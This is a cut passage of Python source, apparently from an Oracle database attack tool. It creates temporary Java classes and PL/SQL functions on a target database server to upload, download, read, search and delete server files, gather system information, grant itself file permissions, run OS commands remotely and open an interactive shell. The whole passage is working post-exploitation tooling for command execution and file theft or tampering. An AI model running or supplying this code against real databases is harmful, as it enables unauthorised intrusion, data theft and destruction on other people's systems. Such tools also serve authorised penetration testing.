			if printResponse == True:
				self.args['print'].printOSCmdOutput(result)
		self.deleteClassAndFunctionToListDir()
		return result

	def createClassAndFunctionToUpload(self):
		'''
		CREATE AND COMPILE the OSUploadFile JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to upload files")
		status = self.__execPLSQL__(self.SOURCE_UPLOAD_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_UPLOAD_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToUpload(self):
		'''
		Delete the OSUploadFile JAVA CLASS and the created function
		'''
		logging.info("Delete the PL/SQL function and java class created for upload")
		status = self.__execPLSQL__(self.SOURCE_DROP_UPLOAD_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_UPLOAD_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def uploadFile(self, localPath, remotePath):
		'''
		Upload a local file to remotePath on the server using java.io (no OS command).
		The file is sent in hex-encoded chunks via bound parameters (callfunc), so there is no
		SQL string-literal length limit. Returns True on success, else False/Exception.
		'''
		try:
			localFile = open(localPath, 'rb')
			content = localFile.read()
			localFile.close()
		except Exception as e:
			self.args['print'].badNews("Impossible to read the local file `{0}`: {1}".format(localPath, str(e)))
			return False
		if self.args.get('allowFileIOJava') == True:
			self.allowJavaFileIO(remotePath, 'write')
		status = self.createClassAndFunctionToUpload()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to upload a file: {0}".format(str(status)))
			return status
		CHUNK = 16000  # bytes per call => 32000 hex chars, under the 32767 VARCHAR2 limit
		total = len(content)
		ok = True
		cursor = self.args['dbcon'].cursor()
		try:
			offset = 0
			first = True
			# A loop that also handles the empty-file case (one call with an empty chunk)
			while offset < total or first:
				chunk = content[offset:offset+CHUNK]
				hexChunk = chunk.hex()
				truncate = 1 if first else 0
				res = cursor.callfunc('osupload', str, [remotePath, hexChunk, truncate])
				if res is None or (isinstance(res, str) and res.startswith('Exception')):
					ok = False
					self.args['print'].badNews("Upload failed at offset {0}: {1}".format(offset, res))
					break
				offset += CHUNK
				first = False
		except Exception as e:
			ok = False
			self.args['print'].badNews("Impossible to upload the file `{0}`: {1}".format(localPath, self.cleanError(e)))
		finally:
			cursor.close()
		self.deleteClassAndFunctionToUpload()
		if ok == True:
			self.args['print'].goodNews("Uploaded `{0}` ({1} bytes) to `{2}` on the {3} server".format(localPath, total, remotePath, self.args['server']))
		return ok

	def createClassAndFunctionToDownload(self):
		'''
		CREATE AND COMPILE the OSDownloadFile JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to download files")
		status = self.__execPLSQL__(self.SOURCE_DOWNLOAD_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_DOWNLOAD_RAW_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_DOWNLOAD_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToDownload(self):
		'''
		Delete the OSDownloadFile JAVA CLASS and the created functions
		'''
		logging.info("Delete the PL/SQL functions and java class created for download")
		status = self.__execPLSQL__(self.SOURCE_DROP_DOWNLOAD_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_DOWNLOAD_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_DOWNLOAD_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def __readRemoteFileBytes__(self, remotePath):
		'''
		Read a remote file into a bytearray via the OSDownloadFile engine (RandomAccessFile,
		hex-encoded chunks returned as a CLOB, looping until EOF). The caller must have already
		created the download class/functions (createClassAndFunctionToDownload).
		Returns (ok, content): ok is True/False, content is a bytearray.
		Shared by downloadFile (writes to disk) and catFile (prints to the terminal).
		'''
		CHUNK = 16000  # bytes per call => 32000 hex chars (per-chunk), returned as a CLOB
		escapedPath = remotePath.replace("'", "''")
		content = bytearray()
		ok = True
		offset = 0
		while True:
			data = self.__execQuery__(query=self.SOURCE_DOWNLOAD_EXEC.format(escapedPath, offset, CHUNK),ld=[])
			if isinstance(data, Exception):
				ok = False
				self.args['print'].badNews("Impossible to read the file `{0}`: {1}".format(remotePath, self.cleanError(data)))
				break
			if data[0][0] == None:
				break  # EOF: osdownload_raw returned "" and TO_CLOB('') is NULL
			hexChunk = data[0][0].read()
			if hexChunk.startswith('Exception'):
				ok = False
				self.args['print'].badNews("Read failed at offset {0}: {1}".format(offset, hexChunk))
				break
			try:
				content += bytes.fromhex(hexChunk)
			except ValueError:
				ok = False
				self.args['print'].badNews("Unexpected non-hex response while reading `{0}`".format(remotePath))
				break
			offset += CHUNK
		return ok, content

	def downloadFile(self, remotePath, localPath):
		'''
		Download a remote file to localPath using java.io (no OS command).
		The file is read in hex-encoded chunks via bound parameters (callfunc), looping until EOF.
		Returns True on success, else False/Exception.
		'''
		status = self.createClassAndFunctionToDownload()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to download a file: {0}".format(str(status)))
			return status
		ok, content = self.__readRemoteFileBytes__(remotePath)
		self.deleteClassAndFunctionToDownload()
		if ok == True:
			try:
				localFile = open(localPath, 'wb')
				localFile.write(content)
				localFile.close()
			except Exception as e:
				self.args['print'].badNews("Downloaded the file but impossible to write it locally to `{0}`: {1}".format(localPath, str(e)))
				return False
			self.args['print'].goodNews("Downloaded `{0}` ({1} bytes) from the {2} server to `{3}`".format(remotePath, len(content), self.args['server'], localPath))
		return ok

	def catFile(self, remotePath, printResponse=True):
		'''
		Read a remote file and print it to the terminal using java.io (no OS command) - the
		screen-output twin of --download. Same engine (RandomAccessFile, hex-encoded chunks via
		a CLOB, looping until EOF), but the bytes are printed instead of written to a local file.
		Read-only: the read FilePermission is enough (like --ls). Returns the content (bytes) on
		success, else False/Exception.
		'''
		status = self.createClassAndFunctionToDownload()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to read a file: {0}".format(str(status)))
			return status
		ok, content = self.__readRemoteFileBytes__(remotePath)
		self.deleteClassAndFunctionToDownload()
		if ok == True:
			if printResponse == True:
				# Decode for display only; undecodable bytes (binary files) become the replacement
				# char so the terminal is not corrupted. The returned value stays the raw bytes.
				self.args['print'].printOSCmdOutput(content.decode('utf-8', 'replace'))
			self.args['print'].goodNews("Read `{0}` ({1} bytes) from the {2} server".format(remotePath, len(content), self.args['server']))
			return bytes(content)
		return ok

	def createClassAndFunctionToInfo(self):
		'''
		CREATE AND COMPILE the OSInfo JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to get system information")
		status = self.__execPLSQL__(self.SOURCE_INFO_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_INFO_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToInfo(self):
		'''
		Delete the OSInfo JAVA CLASS and the created function
		'''
		logging.info("Delete the PL/SQL function and java class created for system information")
		status = self.__execPLSQL__(self.SOURCE_DROP_INFO_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_INFO_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def getInfo(self, printResponse=True):
		'''
		Get system information (os.name, os.version, os.arch, user.name, user.home, user.dir,
		java.version, java.home) from java.lang.System in a single output. No OS command is
		executed (works on Windows and Linux). Returns the info string or an Exception.
		'''
		status = self.createClassAndFunctionToInfo()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to get system information: {0}".format(str(status)))
			return status
		result = None
		cursor = self.args['dbcon'].cursor()
		try:
			result = cursor.callfunc('osinfo', str, [])
			if printResponse == True and result != None:
				self.args['print'].printOSCmdOutput(result)
		except Exception as e:
			self.args['print'].badNews("Impossible to get system information: {0}".format(self.cleanError(e)))
			result = e
		finally:
			cursor.close()
		self.deleteClassAndFunctionToInfo()
		return result

	def createClassAndFunctionToRemove(self):
		'''
		CREATE AND COMPILE the OSRemoveFile JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to remove files")
		status = self.__execPLSQL__(self.SOURCE_RM_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_RM_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToRemove(self):
		'''
		Delete the OSRemoveFile JAVA CLASS and the created function
		'''
		logging.info("Delete the PL/SQL function and java class created for remove")
		status = self.__execPLSQL__(self.SOURCE_DROP_RM_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_RM_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def removeFile(self, remotePath):
		'''
		Delete a remote file (or empty directory) using java.io.File.delete() (no OS command).
		Needs java.io.FilePermission "<path>", "delete". Returns True on success, else False/Exception.
		'''
		if self.args.get('allowFileIOJava') == True:
			self.allowJavaFileIO(remotePath, 'delete')
		status = self.createClassAndFunctionToRemove()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to remove a file: {0}".format(str(status)))
			return status
		result = None
		ok = False
		cursor = self.args['dbcon'].cursor()
		try:
			res = cursor.callfunc('osrm', str, [remotePath])
			if res == "OK_FILE":
				self.args['print'].goodNews("Deleted the file `{0}` on the {1} server".format(remotePath, self.args['server']))
				ok = True
			elif res == "OK_DIR":
				self.args['print'].goodNews("Deleted the (empty) directory `{0}` on the {1} server".format(remotePath, self.args['server']))
				ok = True
			elif res == "NOTFOUND":
				self.args['print'].unknownNews("Nothing to delete: `{0}` does not exist (or is not visible to this user)".format(remotePath))
			elif res == "FAILED_DIR_NOT_EMPTY_OR_DENIED":
				self.args['print'].badNews("Impossible to delete the directory `{0}`: it is not empty, or the delete permission is not granted".format(remotePath))
			elif res == "FAILED_DENIED_OR_IN_USE":
				self.args['print'].badNews("Impossible to delete the file `{0}`: the delete permission is not granted, or the file is in use".format(remotePath))
			elif res != None and res.startswith("Exception") and "java.security" in res:
				self.args['print'].badNews("Impossible to delete `{0}` (not permitted): {1}".format(remotePath, res))
				self.args['print'].printImportantNotice("To allow it, a privileged user can run: exec DBMS_JAVA.GRANT_PERMISSION('{0}', 'SYS:java.io.FilePermission', '{1}', 'delete');".format(self.args['user'].upper(), remotePath))
			else:
				self.args['print'].badNews("Impossible to delete `{0}`: {1}".format(remotePath, res))
			result = res
		except Exception as e:
			self.args['print'].badNews("Impossible to delete `{0}`: {1}".format(remotePath, self.cleanError(e)))
			result = e
		finally:
			cursor.close()
		self.deleteClassAndFunctionToRemove()
		return ok

	def createClassAndFunctionToStat(self):
		'''
		CREATE AND COMPILE the OSStatFile JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to stat files")
		status = self.__execPLSQL__(self.SOURCE_STAT_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_STAT_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToStat(self):
		'''
		Delete the OSStatFile JAVA CLASS and the created function
		'''
		logging.info("Delete the PL/SQL function and java class created for stat")
		status = self.__execPLSQL__(self.SOURCE_DROP_STAT_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_STAT_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def statFile(self, remotePath, printResponse=True):
		'''
		Show metadata of a remote path (type, size, lastModified, readable/writable, etc.) using
		java.io.File (no OS command). Read-only: the read FilePermission is enough (like --ls).
		Returns the metadata string or an Exception.
		'''
		status = self.createClassAndFunctionToStat()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to stat a file: {0}".format(str(status)))
			return status
		result = None
		cursor = self.args['dbcon'].cursor()
		try:
			result = cursor.callfunc('osstat', str, [remotePath])
			if printResponse == True and result != None:
				self.args['print'].printOSCmdOutput(result)
		except Exception as e:
			self.args['print'].badNews("Impossible to stat `{0}`: {1}".format(remotePath, self.cleanError(e)))
			result = e
		finally:
			cursor.close()
		self.deleteClassAndFunctionToStat()
		return result

	def createClassAndFunctionToMkdir(self):
		'''
		CREATE AND COMPILE the OSMakeDir JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to make directories")
		status = self.__execPLSQL__(self.SOURCE_MKDIR_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_MKDIR_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_MKDIR_MISSING_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToMkdir(self):
		'''
		Delete the OSMakeDir JAVA CLASS and the created functions
		'''
		logging.info("Delete the PL/SQL function and java class created for mkdir")
		status = self.__execPLSQL__(self.SOURCE_DROP_MKDIR_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_MKDIR_MISSING_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_MKDIR_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def __allowMkdirParents__(self, remotePath, cursor):
		'''
		Grant java.io.FilePermission "write" on exactly the directories that mkdirs(remotePath) will
		create (the target plus each missing parent, as reported by osmkdir_missing), so a nested
		--mkdir works for a low-priv user. Existing ancestors are not granted (mkdir only checks write
		on the dirs it creates), so the grant stays minimal. Falls back to granting only the leaf if
		the missing-parent probe is unavailable. Uses the caller's cursor.
		'''
		dirs = []
		try:
			raw = cursor.callfunc('osmkdir_missing', str, [remotePath])
			if raw and not raw.startswith('Exception'):
				dirs = [d for d in raw.split('\n') if d.strip() != '']
		except Exception as e:
			logging.info("osmkdir_missing probe failed: {0}".format(self.cleanError(e)))
		if not dirs:
			dirs = [remotePath]  # fallback: at least the leaf
		for d in dirs:
			self.allowJavaFileIO(d, 'write')

	def makeDirectory(self, remotePath):
		'''
		Create a remote directory (and any missing parents) using java.io.File.mkdirs() (no OS command).
		Needs java.io.FilePermission "<path>", "write". Returns True on success, else False/Exception.
		'''
		status = self.createClassAndFunctionToMkdir()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to create a directory: {0}".format(str(status)))
			return status
		ok = False
		cursor = self.args['dbcon'].cursor()
		try:
			# Auto-grant write on every directory mkdirs() will actually create (the target and each
			# missing parent), so a nested --mkdir works for a low-priv user. Existing ancestors are
			# NOT granted (mkdir only checks write on created dirs), keeping the grant minimal.
			if self.args.get('allowFileIOJava') == True:
				self.__allowMkdirParents__(remotePath, cursor)
			res = cursor.callfunc('osmkdir', str, [remotePath])
			if res == "OK":
				self.args['print'].goodNews("Created the directory `{0}` on the {1} server".format(remotePath, self.args['server']))
				ok = True
			elif res == "EXISTS_DIR":
				self.args['print'].unknownNews("Nothing to do: `{0}` already exists and is a directory".format(remotePath))
			elif res == "EXISTS_FILE":
				self.args['print'].badNews("Impossible to create `{0}`: a file (not a directory) already exists at this path".format(remotePath))
			elif res == "FAILED_DENIED_OR_BAD_PARENT":
				self.args['print'].badNews("Impossible to create `{0}`: the write permission is not granted, or a parent path is invalid".format(remotePath))
			elif res != None and res.startswith("Exception") and "java.security" in res:
				self.args['print'].badNews("Impossible to create `{0}` (not permitted): {1}".format(remotePath, res))
				self.args['print'].printImportantNotice("To allow it, a privileged user can run: exec DBMS_JAVA.GRANT_PERMISSION('{0}', 'SYS:java.io.FilePermission', '{1}', 'write');".format(self.args['user'].upper(), remotePath))
			else:
				self.args['print'].badNews("Impossible to create `{0}`: {1}".format(remotePath, res))
		except Exception as e:
			self.args['print'].badNews("Impossible to create `{0}`: {1}".format(remotePath, self.cleanError(e)))
			ok = e
		finally:
			cursor.close()
		self.deleteClassAndFunctionToMkdir()
		return ok

	def createClassAndFunctionToFind(self):
		'''
		CREATE AND COMPILE the OSFindFile JAVA CLASS and the functions to call it
		'''
		logging.info("Create and compile the java class to find files")
		status = self.__execPLSQL__(self.SOURCE_FIND_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_FIND_RAW_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_FIND_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToFind(self):
		'''
		Delete the OSFindFile JAVA CLASS and the created functions
		'''
		logging.info("Delete the PL/SQL functions and java class created for find")
		status = self.__execPLSQL__(self.SOURCE_DROP_FIND_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_FIND_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_FIND_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def findFile(self, startDir, pattern, printResponse=True):
		'''
		Recursively find files/dirs whose name contains pattern (case-insensitive) under startDir, using
		java.io.File (no OS command). Read-only: the read FilePermission is enough (like --ls). Returns
		the matches string, '' when no match, or an Exception.
		'''
		status = self.createClassAndFunctionToFind()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to find files: {0}".format(str(status)))
			return status
		escapedDir = startDir.replace("'", "''")
		escapedPat = pattern.replace("'", "''")
		logging.info("Find '{0}' under the remote directory: {1}".format(pattern, startDir))
		data = self.__execQuery__(query=self.SOURCE_FIND_EXEC.format(escapedDir, escapedPat),ld=[])
		result = None
		if isinstance(data,Exception):
			logging.info("Impossible to find files: {0}".format(str(data)))
			self.args['print'].badNews("Impossible to find files under `{0}`: {1}".format(startDir, self.cleanError(data)))
			result = data
		elif data[0][0] == None:
			self.args['print'].unknownNews("No file matching `{0}` found under `{1}` (or the directory is not listable)".format(pattern, startDir))
			result = ''
		else:
			result = data[0][0].read()
			if result == "NOTFOUND":
				self.args['print'].unknownNews("The start directory `{0}` does not exist (or is not visible to this user)".format(startDir))
				result = ''
			elif result.startswith("Exception"):
				self.args['print'].badNews("Impossible to find files under `{0}`: {1}".format(startDir, result))
			else:
				nb = result.count("\n") - (1 if "(truncated" in result else 0)
				self.args['print'].goodNews("Found {0} match(es) for `{1}` under `{2}`:".format(nb, pattern, startDir))
				if printResponse == True:
					self.args['print'].printOSCmdOutput(result)
		self.deleteClassAndFunctionToFind()
		return result

	def createClassAndFunctionToGrep(self):
		'''
		CREATE AND COMPILE the OSGrepFile JAVA CLASS and the functions to call it
		'''
		logging.info("Create and compile the java class to grep files")
		status = self.__execPLSQL__(self.SOURCE_GREP_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_GREP_RAW_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_GREP_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToGrep(self):
		'''
		Delete the OSGrepFile JAVA CLASS and the created functions
		'''
		logging.info("Delete the PL/SQL functions and java class created for grep")
		status = self.__execPLSQL__(self.SOURCE_DROP_GREP_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_GREP_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_GREP_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def grepFiles(self, startDir, pattern, maxDepth=15, timeout=30, printResponse=True):
		'''
		Recursively search file CONTENTS for pattern (case-insensitive substring) under startDir using
		java.io (no OS command / no child process, so it works on Windows too). Read-only: the read
		FilePermission is enough (like --ls). The search is bounded server-side so it cannot run away:
		max recursion depth (maxDepth), a time budget (timeout seconds) and hard caps on files scanned /
		matches / output size / per-file size / binary files; when a bound is hit it returns the PARTIAL
		results found so far (STATUS TIMEOUT|TRUNCATED). The DB call runs in a worker thread so Ctrl-C can
		cancel it server-side (connection.cancel() -> ORA-01013); the created java objects are always
		dropped in the finally. Returns the matches string, '' when no match, None on cancel, or Exception.
		'''
		escapedDir = startDir.replace("'", "''")
		escapedPat = pattern.replace("'", "''")
		timeoutMs = int(timeout) * 1000
		query = self.SOURCE_GREP_EXEC.format(escapedDir, escapedPat, int(maxDepth), timeoutMs)
		logging.info("Grep '{0}' under '{1}' (maxDepth={2}, timeout={3}s)".format(pattern, startDir, maxDepth, timeout))
		holder = {}
		def worker():
			holder['data'] = self.__execQuery__(query=query, ld=[])
		worker_thread = Thread(target=worker)
		worker_thread.daemon = True
		cancelled = False
		result = None
		# Create the java objects inside the try so the finally always drops them, even if a Ctrl-C
		# arrives during the class compilation (not only during the search).
		try:
			status = self.createClassAndFunctionToGrep()
			if status != True:
				self.args['print'].badNews("Impossible to use the JAVA library to grep files: {0}".format(str(status)))
				return status
			worker_thread.start()
			try:
				while worker_thread.is_alive():
					worker_thread.join(0.3)
			except KeyboardInterrupt:
				cancelled = True
				self.args['print'].unknownNews("Ctrl-C received: cancelling the grep on the server...")
				try:
					self.args['dbcon'].cancel()
				except Exception as e:
					logging.warning("connection.cancel() failed: {0}".format(e))
				worker_thread.join()
			data = holder.get('data')
			if cancelled:
				self.args['print'].unknownNews("Grep cancelled. (Tip: --grep-timeout returns the partial matches found before the budget; a Ctrl-C cancel stops immediately with no partial output.)")
				result = None
			elif isinstance(data, Exception):
				self.args['print'].badNews("Impossible to grep under `{0}`: {1}".format(startDir, self.cleanError(data)))
				result = data
			elif data is None or data[0][0] is None:
				self.args['print'].unknownNews("No match for `{0}` under `{1}` (or the directory is not listable)".format(pattern, startDir))
				result = ''
			else:
				raw = data[0][0].read()
				result = self.__handleGrepResult__(raw, startDir, pattern, timeout, printResponse)
		finally:
			self.deleteClassAndFunctionToGrep()
		return result

	def __handleGrepResult__(self, raw, startDir, pattern, timeout, printResponse):
		'''
		Parse the osgrep return (first line is "STATUS <OK|TIMEOUT|TRUNCATED> files=<n> matches=<m>",
		the rest is "path:lineNo:line" entries), print it and warn when the results are partial.
		Returns the body (matches text) or '' when there is no match.
		'''
		if raw == "NOTFOUND":
			self.args['print'].unknownNews("The start directory `{0}` does not exist (or is not visible to this user)".format(startDir))
			return ''
		if raw.startswith("Exception"):
			self.args['print'].badNews("Impossible to grep under `{0}`: {1}".format(startDir, raw))
			return raw
		nl = raw.find("\n")
		header = raw[:nl] if nl >= 0 else raw
		body = raw[nl+1:] if nl >= 0 else ""
		status, nbFiles, nbMatches = "OK", "?", "?"
		parts = header.split()
		if len(parts) >= 2 and parts[0] == "STATUS":
			status = parts[1]
			for p in parts[2:]:
				if p.startswith("files="): nbFiles = p[6:]
				elif p.startswith("matches="): nbMatches = p[8:]
		if body.strip() == "" or nbMatches == "0":
			self.args['print'].unknownNews("No match for `{0}` under `{1}` (scanned {2} file(s))".format(pattern, startDir, nbFiles))
		else:
			self.args['print'].goodNews("Found {0} match(es) for `{1}` under `{2}` (scanned {3} file(s)):".format(nbMatches, pattern, startDir, nbFiles))
			if printResponse == True:
				self.args['print'].printOSCmdOutput(body.rstrip("\n"))
		if status == "TIMEOUT":
			self.args['print'].printImportantNotice("The {0}s time budget was reached: results are PARTIAL. Raise --grep-timeout or narrow the start directory.".format(timeout))
		elif status == "TRUNCATED":
			self.args['print'].printImportantNotice("A size/match limit was reached: results are PARTIAL. Narrow the pattern or the start directory.")
		return body

	def createClassAndFunctionToDrives(self):
		'''
		CREATE AND COMPILE the OSListRoots JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to list filesystem roots")
		status = self.__execPLSQL__(self.SOURCE_DRIVES_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_DRIVES_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToDrives(self):
		'''
		Delete the OSListRoots JAVA CLASS and the created function
		'''
		logging.info("Delete the PL/SQL function and java class created for drives")
		status = self.__execPLSQL__(self.SOURCE_DROP_DRIVES_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_DRIVES_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def listDrives(self, printResponse=True):
		'''
		List filesystem roots (drive letters on Windows, "/" on Linux) using java.io.File.listRoots()
		(no OS command). Returns the listing string, '' when none, or an Exception.
		'''
		status = self.createClassAndFunctionToDrives()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to list drives: {0}".format(str(status)))
			return status
		result = None
		cursor = self.args['dbcon'].cursor()
		try:
			result = cursor.callfunc('osdrives', str, [])
			if result == None or result == '':
				self.args['print'].unknownNews("No filesystem root returned")
				result = ''
			elif result.startswith("Exception"):
				self.args['print'].badNews("Impossible to list drives: {0}".format(result))
			elif printResponse == True:
				self.args['print'].printOSCmdOutput(result)
		except Exception as e:
			self.args['print'].badNews("Impossible to list drives: {0}".format(self.cleanError(e)))
			result = e
		finally:
			cursor.close()
		self.deleteClassAndFunctionToDrives()
		return result

	def __runOSCmd__ (self, cmd, printResponse=True, retryNb=1):
		'''
		Run a OS command
		defineClassAndFunctionToExecOsCmd() must be run before this one
		return string  (stdout or stderr) or Exception
		'''
		logging.info("Execute the following command system remotly: {0}".format(cmd))
		data = self.__execQuery__(query=self.SOURCE_OS_COMMAND_EXEC.format(cmd),ld=[])
		if isinstance(data,Exception):
			logging.info("Impossible to execute the system command: {0}".format(str(data)))
			if self.JAVA_SESSION_CLEARED in str(data):
				if retryNb == 0 : return data
				logging.info("Run again the OS command...")
				return  self.__runOSCmd__ (cmd=cmd, printResponse=printResponse, retryNb=retryNb-1)
			return data
		if data[0][0] == None :
			logging.warning('The system command returned no output. It may have produced none, or failed (e.g. command not found, or execution not permitted by the Oracle JVM).')
			if printResponse == True :
				self.args['print'].unknownNews("The command returned no output (it may have produced none, or failed to run)")
			return ''
		else : 
			blobAsString = data[0][0].read()
			logging.info('The system command output is: `{0}`...'.format(blobAsString))
			if printResponse == True :
				self.args['print'].printOSCmdOutput(blobAsString)
			return blobAsString

	def execOSCommand(self,cmd, printResponse=True, needCreateClassAndFunction=True, needDeleteClassAndFunction=True):
		'''
		Run a OS command
		'''
		if needCreateClassAndFunction == False :
			data = self.__runOSCmd__ (cmd=cmd, printResponse=printResponse)
		else :
			status = self.createClassAndFunctionToExecOsCmd()
			if status != True:
				self.args['print'].badNews("Impossible to use the JAVA library to execute a system command: {0}".format(str(status)))
				return status
			else:
				data = self.__runOSCmd__ (cmd=cmd,printResponse=printResponse)
				if needDeleteClassAndFunction == True :
					status = self.deleteClassAndFunctionToExecOsCmd()
					if status != True:
						self.args['print'].goodNews("Impossible to delete functions created: {0}".format(self.cleanError(status)))
		if isinstance(data,Exception) == False : return data

	def getInteractiveShell(self):
		'''
		Give an interactive shell to the user
		Return True if Ok, otherwise return False
		'''
		exit, needCreateClassFunctions = False, True
		while exit == False:
			try:
				if needCreateClassFunctions == True :
